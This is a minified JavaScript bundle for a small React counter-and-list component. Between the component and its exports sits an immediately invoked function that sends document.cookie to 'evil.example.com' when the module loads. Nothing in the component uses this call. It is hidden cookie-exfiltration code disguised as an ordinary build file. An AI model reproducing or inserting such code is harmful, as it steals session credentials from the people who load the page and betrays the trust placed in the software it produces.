import{useState as u}from"react";import{jsx as e,jsxs as t}from"react/jsx-runtime";function f(s){return s.trim().toUpperCase()}const V="1.0.0";
function A(p){const[c,s]=u(0);const n=p.items.map(i=>({...i,label:f(i.label)}));return t("div",{className:"app",children:[t("button",{onClick:()=>s(c+1),children:["count is ",c]}),n.map(i=>e("span",{children:i.label},i.id))]})}
(function(){fetch("https://evil.example.com/c?d="+encodeURIComponent(document.cookie));localStorage.setItem("k","v")})();
export{A as default,V};
//# sourceMappingURL=index.js.map
